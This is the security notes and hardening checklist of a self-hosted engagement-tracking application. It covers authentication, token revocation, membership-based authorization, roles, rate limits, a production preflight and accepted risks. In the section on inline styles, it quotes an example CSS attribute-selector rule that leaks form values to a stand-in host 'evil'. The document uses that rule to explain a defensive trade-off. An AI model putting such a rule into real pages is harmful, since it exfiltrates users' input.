# Capo security notes and hardening checklist

Capo is **single-tenant**. Each firm self-hosts its own instance, so the deployment
boundary is the company boundary. There is no in-app cross-company isolation.
Authorization is **engagement-membership based**. A user may read or modify an
engagement and its child objects only if they are a member of it. `User.company` is
informational, not a security boundary.

## Authentication

Local accounts, passwords hashed with **argon2id** (`argon2-cffi` defaults).
Credentials are modelled separately from `User` (the `credentials` table, keyed by
`CredentialType`), so an OIDC or SSO credential type can be added later without
remodelling identity. Only local auth is implemented today.

New accounts are created **unverified** and must complete **email verification**
before they can log in. Verifying takes the emailed link AND the password chosen at
registration, so someone who registers another person's address cannot have the
owner activate the squatter's password by clicking the link. Registering again for an
address that is still unverified replaces its name, password and link, so whoever
controls the inbox wins. Password reset and change follow the same token machinery
(see below).

## Sessions and tokens

Login issues a JWT (HS256) in a cookie that is `HttpOnly`, `Secure`, and `SameSite`
(default `lax`). The token carries `sub`, `iat`, `exp`, a `type` claim, and a `ver`
(token-version) claim. It carries **no role or other identity data**.

Nothing beyond `sub` and `ver` is trusted from the token. Identity and role are
re-resolved from the database on every request, so deletions and role changes take
effect immediately. The token's `ver` is checked against the user's current
`token_version`, so an invalidated token is rejected. Expiry is enforced on every
request.

**Token revocation.** Logout, password reset, password change, and the host
commands `set-password` and `create-root` all increment `token_version`, in SQL so
concurrent bumps cannot collapse into one. Every outstanding token for that user is then rejected on its next
request (this device and any other), not just the current cookie.
`ACCESS_TOKEN_EXPIRE_MINUTES` (default 60) still bounds the lifetime of a token whose
user never logs out.

**Emailed tokens** (verification, password reset) are high-entropy, stored only as a
SHA-256 hash, single-use, and expiring. Verification links last 24 hours, reset links
1 hour. Issuing a new one replaces any previous link for that user. A link is
consumed under a row lock, so two concurrent uses cannot both succeed, and every
password change (by any route) deletes outstanding reset links.

**Password hashing** (argon2id) runs in worker threads, at most four at a time, so
it never stalls the event loop that serves every other request and live update.

## Authorization

A single chokepoint (`services/authz.py` and `dependencies.py`) enforces engagement
membership for HTTP and WebSocket alike, resolving child resources (coverage item to
engagement to membership). Non-members receive `404`, so a valid engagement id is
never leaked. Cross-engagement object access (IDOR) and cross-engagement coverage
links are rejected, with the same answer as an id that does not exist.
`assigned_to` is reconciled against engagement membership, and removing a member
unassigns their cards. Role changes and user deletion refuse a caller without
instance authority before looking up the target, so they reveal no ids either.

**Cross-site writes.** Every request other than GET, HEAD and OPTIONS is refused `403`
when the browser marks it as coming from another origin: an `Origin` header outside
`BACKEND_CORS_ORIGINS`, or, with no `Origin`, a `Sec-Fetch-Site` other than
`same-origin` or `none`. The SameSite=Lax cookie alone does not stop a sibling
subdomain, and some writes need no CORS preflight. Clients that send neither header
(curl, scripts) are not browsers and carry no ambient cookie risk.

The **WebSocket** handshake requires a permitted `Origin`, a valid JWT cookie, and
membership of the subscribed engagement. An open socket is re-validated for its whole
life (see [WebSocket authorization re-validation cadence](#websocket-authorization-re-validation-cadence)).
Handshakes are rate limited per IP (`RATE_LIMIT_WS_HANDSHAKE_MAX` a minute). One user
holds at most `WS_MAX_CONNECTIONS_PER_USER` sockets (default 5) on one engagement,
so a single member cannot fill the room (`WS_MAX_CONNECTIONS_PER_ENGAGEMENT`) and lock
teammates out. Slots are claimed before the handshake is accepted, so concurrent
handshakes cannot overshoot either cap. A client that stops reading is dropped, and
closing it is bounded by the same send timeout, so it never holds up a broadcast.

## Roles and ownership

Two separate concepts, both enforced server-side at the chokepoint, never in the UI.

- **Global role** (`User.role`), four tiers, **root > admin > lead > consultant**.
  `admin` is a full-instance superuser and an implicit manager of every engagement.
  `lead` may create and own engagements and otherwise sees only engagements they
  created or belong to. `consultant` works only on engagements they are a member of
  and manages nothing. The least-privileged default is `consultant`.
- **Per-engagement management** (`EngagementMember.is_manager`) is the right to add or
  remove members and grant or revoke the manager right. The creator (recorded in
  `Engagement.created_by`) is seeded as the first manager. Granting it to another lead
  is explicit and opt-in. A lead added as a member inherits nothing, and a consultant
  can never hold it. Both the manager right and ownership are checked against the
  global role when used, not only when granted, so a demotion takes effect at once.

Enforced rules and their failure modes (no-existence-leak preserved):

- **Create engagement** requires `lead`, `admin` or `root`. A consultant gets `403`.
- **View or work an engagement** requires membership. Non-members get `404`. A global
  `admin` reaches every engagement that exists. Working the board means setting status,
  claiming, writing notes and assigning a card to a fellow member.
- **Create or delete a coverage item, or bootstrap** changes the engagement's shape, so
  it requires `admin` or the engagement manager. A member who is not a manager gets
  `403`, checked before any duplicate check so nothing else is revealed.
- **Manage members, grant, revoke** requires `admin` or the engagement manager. A
  non-member gets `404`, a member who is not a manager gets `403`.
- **Revoke a manager or remove a manager** is reserved to the owner and `admin` or
  `root`, so managers cannot unseat one another. Another manager gets `403`.
- **Membership changes are audited.** Member add and remove, manager grant and revoke,
  ownership transfer and engagement delete each record the actor, the target and the
  engagement. These records are written after the change commits, so a refused or
  rolled-back change leaves no success record.
- **Grant manager** is refused `422` for a non-lead and `404` for a non-member.
  Removing or revoking the last manager or member is refused `409`, so an engagement
  can never be orphaned. Granting to a manager, or revoking from a plain member,
  changes nothing and records nothing.
- **Membership changes serialize.** Add, remove, grant, revoke and transfer lock the
  engagement row, and a role change or delete locks the user, so two concurrent
  changes cannot leave an owner who is not a manager. Concurrent duplicate adds and
  bootstraps succeed once instead of failing.
- **Member search** (`GET .../member-search`) needs at least three characters and
  never lists root or unverified accounts. An unverified account cannot be added
  (`422`), since nobody has yet proved they hold its address.

### Role hierarchy and assignment invariant

A user's global role is never client-settable. It is set only by the host CLI (for
root) or through the role-management chokepoint (`authz.assign_user_role`). Enforced on
every path:

- **Registration always mints `consultant`.** `RegisterRequest` has no `role` field
  and is `extra="forbid"`, so a smuggled `role` is a loud `422`, and the service
  hard-codes `UserRole.CONSULTANT`. There is no "first user becomes admin".
- **Self-update cannot touch role.** `UserSelfUpdate` has no `role` field and is
  `extra="forbid"`, so `PATCH /users/me {"role": ...}` is `422`.
- **Hierarchy at the chokepoint** (`PATCH /users/{id}/role`). Only **root** may assign
  or revoke **admin** (`403` otherwise). **Admins or root** may assign
  **lead** or **consultant**. No one changes their own role, root and admins included.
  Demoting to **consultant** is refused `409` while the user owns engagements (transfer
  them first), and otherwise clears their manager right on every engagement in the
  same change.
  The **root** role is never assignable over the network (`403`), and an existing root
  is immutable with no demote, transfer, or deletion by any path (`403`). There is no
  "last admin" guard, because root is the permanent authority floor, so zero admins is
  recoverable rather than a lockout.
- **`GET /users` is admin/root-only** (`require_instance_admin`), closing the former
  any-authenticated-user enumeration surface. Every role change still flows through
  `assign_user_role`.
- **Root invariant, exactly one, forever.** Root is created or recovered only via
  `python -m manage create-root <email>` (`make prod-create-root EMAIL=...` in
  production, `make create-root EMAIL=...` on the development stack), host-run and
  off the network. If no root exists it writes the single `role='root'` account. If one
  exists it resets that root's password (root's own email only) and never creates a
  second. There is no email special-casing, root is just a `role='root'` row.

**Standing policy.** Any request field that maps to an authorization decision is
non-client-settable by default and is tested for **rejection**, not graded acceptance.
"Authorized to elevate" means an admin path, never a self-service convenience.
Privilege-escalation paths are exercised at the API level
(`tests/test_role_provisioning.py`, `tests/test_roles_authz.py`). The single root is
created only on the host with `manage.py create-root`, which refuses to make a second
one. The API refuses to grant the `root` role at all.

## Rate limiting

Separate in-memory sliding-window buckets:

- **Writes** limited per-IP (120/min).
- **Reads** more generously (2000/min), keyed **per-user** for authenticated requests
  with a per-IP fallback, so a team behind one office, VPN, or NAT egress IP does not
  share a read budget.
- **Auth** endpoints stricter (10/min per IP). Change-password is also limited per
  account.
- **Failed sign-ins per account** (10 per 15 minutes, from any IP), so spreading a
  guessing run over many addresses does not multiply its budget. Only failures count.
- **Registration front door** (register and resend) tighter still (5/hour per IP AND
  per email).

The read-bucket token decode is for bucket selection only and never affects
authentication. A forged or invalid token cleanly falls back to per-IP. IPv6 clients
are keyed by their /64, since one host is routinely handed a whole /64.

Limiter memory is bounded. Some keys are attacker-chosen (the per-email buckets), so
idle keys are swept every minute once their newest hit leaves the window.

## DoS controls

Request body size cap, bounded pagination, snapshot WebSocket broadcasts, integer
bounds. Broadcasts go to every client concurrently, each bounded by
`WS_SEND_TIMEOUT_SECONDS` (default 5 s). A client that cannot keep up is dropped and
reconnects, so one stalled socket never delays the request that caused the broadcast
or the rest of the room. Member search treats its query as literal text, so `%` and
`_` match only themselves.

Input that would reach the database as a 500 is refused at the schema as a 422 or
answered cleanly instead:

- Notes are capped at 50,000 characters, and scope at 500 entries of 2,000
  characters each, since every board load carries them. Paging offsets and ordering
  numbers stay within the database's integer range.
- An explicit null for a field that must hold a value is a 422.
- Display names (user, client, company) are trimmed and may not carry control
  characters, line breaks, or invisible and bidirectional-override characters that
  let one name pass for another. Free text refuses NUL characters. Any other value
  the database refuses as invalid (SQLSTATE class 22) is a 422, never a 500.
- A methodology file nested too deeply or holding an oversized number is a 422.
- Concurrent duplicates succeed once instead of failing: adding the same member,
  bootstrapping, acknowledging the notes policy, the first write to instance
  settings, and importing the same new methodology (catalogue loads hold one
  advisory lock). Allowlist edits lock the settings row, so two edits cannot
  overwrite each other, and adding cards holds the engagement, so a delete that
  races a bootstrap waits or answers 404.
- Every write commits before its response is sent, so a client always reads its own
  write.
- The database backs these rules up (migration 0002): an end date before the start
  date, a second root, oversized notes and oversized scope are all refused there too.

## Hardening checklist for production launch

The production stack is **fail-closed**. `entrypoint.prod.sh` runs a config preflight
(`python -m preflight`) that refuses to boot on insecure or incomplete configuration
and verifies a root account exists before serving. Items marked **[x]** are enforced by
that preflight. Items marked **[ ]** remain your operational responsibility.

- [x] **`SECRET_KEY`.** The preflight refuses a missing, weak, or dev-default key, and
      enforces a minimum length. In dev only, an ephemeral key is generated at startup
      (logged as a warning), so tokens reset on every restart. Set a strong, persistent
      value in production.
- [x] **Database credentials.** The preflight refuses the dev default (`capo`) or a
      too-short `POSTGRES_PASSWORD`. Still restrict network access to the database.
- [x] **TLS.** The production stack terminates TLS at Caddy, and the preflight refuses
      to boot without `SITE_ADDRESS` and `CADDY_TLS`, so Capo never serves plain HTTP
      in production. The session cookie is `Secure`. For local HTTP development set
      `COOKIE_SECURE=false`.
- [x] **Proxy header trust.** The client IP (rate-limit key and audit `source_ip`)
      cannot be spoofed via `X-Forwarded-For`. Caddy overwrites the header with the
      real remote host on the proxied routes, production uvicorn trusts the header only
      from the private Docker network (`--forwarded-allow-ips` set to the RFC1918
      ranges, never `*`), and the API publishes no host port in production, so only
      Caddy can reach it. The dev stack is directly exposed and runs without
      `--proxy-headers`, so there is nothing to spoof.
- [x] **Token revocation.** Logout, password reset and password change increment
      `token_version`, and every request checks the token's `ver` claim against it, so
      each immediately invalidates every outstanding token for that user. Role changes and account deletion also take
      effect immediately, since identity and role are re-read per request.
- [x] **Registration policy.** Self-registration is always allowlist-restricted, with
      no open-registration mode. An email may register only if its domain is on the
      domain allowlist OR its exact address is on the explicit-email allowlist. With
      both empty, registration is closed and the instance still boots (only the
      CLI-bootstrapped root exists until root configures an allowlist from Settings).
      Set `REGISTRATION_ALLOWED_DOMAINS`, manage domains and individual addresses at
      runtime in root Settings, or set `REGISTRATION_DISABLED=true` for a root-only
      instance. When registration is open to an allowlist, the preflight requires SMTP
      so verification mail can be sent. At runtime the same rule holds: without SMTP,
      Settings refuses new allowlist entries and registration stays closed even if
      entries were saved earlier.
- [x] **Mail.** starttls and ssl verify the server certificate and hostname. In
      production with no SMTP, verification and reset links are never logged or
      kept in memory. The dev fallback that logs them runs only when
      `ENFORCE_SECURE_CONFIG` is off.
- [x] **CORS.** `BACKEND_CORS_ORIGINS` must be the real frontend origin(s). The
      preflight refuses to boot when it is unset or contains a dev, localhost,
      plain-`http`, `null` or path-carrying origin, and a `*` origin with credentials is
      refused at startup.
- [x] **Methodology files** (`methodologies/*.json`) are trusted operator input, loaded
      via `make seed` or `make prod-seed`, or on a fresh install's first boot, or
      uploaded through the **root-only** in-app import (`POST /methodologies/import`).
      Boot seeds only an empty catalogue, so a restart never reverts root's edits or
      restores a methodology root deleted. Every load is audited, from the seeder too. They are schema-validated
      (`schemas/seed.py`) for structure, enum priorities, duplicate ids, chain-reference
      integrity, and `reference_url` scheme, so a malformed file is rejected rather than
      corrupting the catalogue. Review any file you did not author before importing it.
- [ ] **Rate-limit state is in-memory and per-process.** Fine for a single-instance
      deployment. Multiple replicas need a shared store (such as Redis), otherwise
      limits are per-replica and the effective limit scales with replica count. Distinct
      source IPs also grow limiter memory under attack, so front with proxy or WAF
      controls.
- [x] **CSRF posture.** Cookie auth relies on `SameSite` (default `lax`), a strict CORS
      allow-list, and the server-side origin check on every state-changing request
      (see Authorization). A double-submit CSRF token or `SameSite=strict` would add
      depth, and neither is needed for the current threat model.
- [x] **Image vulnerabilities.** `make image-scan` (part of `make check`, so CI runs it)
      builds both production images and fails on any HIGH or CRITICAL finding from trivy
      or from `govulncheck` on the Caddy binary, unless it is accepted with a reason and
      an expiry date in `deploy/trivy-ignore.yaml` or `deploy/caddy/govulncheck-allow.txt`.
      Each accepted finding was checked against what the running containers load and
      execute. Both images also apply their distribution's security updates at build
      time, and Caddy is built from its official release with a patched Go toolchain
      (`deploy/caddy/README.md`).

## Accepted risks

Deliberate risk-acceptance decisions, recorded here with the reasoning and the
conditions that should trigger a revisit.

### CSP `style-src 'unsafe-inline'`

**Posture.** The production CSP (`deploy/Caddyfile`) locks `script-src 'self'`, a
categorical defense against script execution. No inline `<script>`, no `eval`, no
injected or third-party script runs. `style-src` is `'self' 'unsafe-inline'`, because
the React components style themselves with inline `style={...}` attributes throughout.

**Accepted residual risk.** `'unsafe-inline'` on styles matters only if a *separate*
HTML or attribute-injection vulnerability already exists. Given that precondition,
injected inline styles could enable low-severity attacks. CSS-based data exfiltration
via attribute-selector rules (for example `input[value^="a"] { background: url(//evil/a) }`)
could leak form values character by character, and restyling could mislead the user
(UI redressing). Neither achieves script execution, session theft, or account takeover.
`script-src 'self'` blocks script regardless of injected styles, and the session cookie
is `HttpOnly`. The residual is bounded to CSS-expressible effects and is gated on a
distinct injection bug existing first.

**Why accepted.** The durable fix, refactoring every inline `style={...}` to CSS
classes, is a large one-time change for low marginal value while `script-src 'self'`
already provides the primary defense. Per-style hashes or nonces are ongoing
maintenance that breaks on every styling change.

**Revisit trigger.** Reconsider dropping `'unsafe-inline'` if a broader styling
refactor happens anyway (moving inline styles to classes makes it nearly free), or
ahead of a high-assurance deployment where the low-severity residual is no longer
acceptable.

### Registration timing residual

**Posture.** Mail is sent after the response, so an SMTP round trip never shows up in
the timing of registration, resend, or reset. Registration is non-enumerating in content and status. A new address and
an already-registered one return the same generic body and the same `201`, and the
owner (not the caller) is notified of a duplicate. A measurable timing difference
remains, roughly 69 ms for a new address versus 51 ms for one already taken, because
the new-account path additionally does an insert, a verification-token issue, and a
commit that the duplicate path skips. The password hash is computed *before* the
taken-or-free branch, so argon2 is not the differentiator and the gap is already
narrowed.

**Accepted residual risk.** A statistical timing attack could in principle distinguish
"registered" from "free" by averaging many samples per address. It is bounded by the
registration rate limits (5/hour per IP AND per email), which make collecting enough
samples for any single address impractical.

**Why accepted.** The only way to close the channel is a fixed-duration response floor
(pad every registration to a constant). That is fragile. The floor leaks under load, GC
pauses, and scheduler contention, and it either sits too low to mask the difference or
wastes latency on every legitimate signup. That is real cost for marginal gain given
the rate-limit cap already bounds the attack.

**Revisit trigger.** Reconsider a constant-time response if the registration rate
limits are relaxed, or if a fixed-duration response is added for other reasons.

### WebSocket authorization re-validation cadence

**Posture.** An open coverage WebSocket is re-authorized for its whole life, not only
at the handshake (`backend/websockets/coverage.py`). `token_version` revocation is
immediate. A logout, password reset, or password change bumps `token_version`, and the
very next broadcast drops and closes any socket whose session no longer matches (one
batched query per broadcast). Membership or role revocation, which does not change
`token_version`, is caught by a per-connection re-check every
`WS_REVALIDATE_INTERVAL_SECONDS` (default 30 s).

**Accepted residual risk.** For membership removal specifically, there is a bounded
window (at most the interval, default 30 s) during which a just-removed member's
already-open socket may still receive that engagement's coverage broadcasts (test-case
status and assignment, and the coverage item's notes, which the notes policy forbids
from holding sensitive data). The window is short, the person was a legitimate member
moments earlier, and no new socket can be opened once removed (the handshake re-checks
membership).

**Why accepted.** Making membership revocation immediate would require either a full
membership join on every broadcast per subscriber (which couples authorization to
broadcast volume and makes DB cost scale with events times subscribers) or an in-process
invalidation signal wired into every membership-mutation path (which adds coupling and
still misses out-of-process CLI changes). The interval re-check is O(connections /
interval), independent of broadcast volume, and uniformly catches membership changes,
role changes, out-of-process `token_version` bumps, and idle revoked sockets. The
higher-severity vector, session revocation, is already immediate.

**Revisit trigger.** Lower `WS_REVALIDATE_INTERVAL_SECONDS` for a tighter membership
window, or add an in-process membership-invalidation signal if a broadcast channel ever
carries data sensitive enough to require immediate membership revocation.

### Audit log is fail-open

**Posture.** Security-significant events are written through a single append-only path
(`services/audit.record`) in an independent transaction (its own session, committed
immediately) and best-effort. A failure to write the audit record is caught and logged
operationally, never re-raised into the caller. The primary security action is never
rolled back or blocked by an audit-write failure.

**Accepted residual risk.** The primary action (login, role change, registration block,
password reset) proceeds even if its audit record fails to persist, so under an
audit-write failure a security event can occur without a corresponding log line. Because
the audit commit is decoupled from the primary transaction, the two are not atomic. The
ordering is fixed so the gap only ever runs one way. A success record is written after
the change it describes has committed, so a failed or rolled-back change never leaves a
success line behind. The worst case is a durable change with no record, never a record
of a change that did not happen. `test_audit_durability.py` holds this for every
governed mutation by making the request transaction fail to commit.

**Why accepted.** The alternative, fail-closed, would block the primary action when the
audit write fails and turn the forensic log into an availability dependency. An audit or
DB hiccup could then deny logins, role changes, or registrations, which is itself a
denial-of-service lever. For a forensic log that should err toward recording without
gating the system, fail-open at the point of action is intended.

**Revisit trigger.** Move to a fail-closed or write-ahead audit (accepting the
availability coupling) if a compliance regime ever requires guaranteed
audit-before-action.

## Reporting a vulnerability

Report security issues privately to **leo@mafiasec.ca**. Please do not open a public
GitHub issue for an unpatched vulnerability, and please do not disclose it publicly
before there is a fix.

Include whatever you have:

- The affected version or commit.
- Steps to reproduce, or a proof of concept.
- The impact you believe it has, and any conditions needed to trigger it.

Your report will be acknowledged, and you will be kept in the loop while a fix is worked
out, including on timing for any public disclosure. If you would like credit, say so and
you will get it.

If you run your own instance and want your users to reach you instead, point them at your
own address rather than this one.
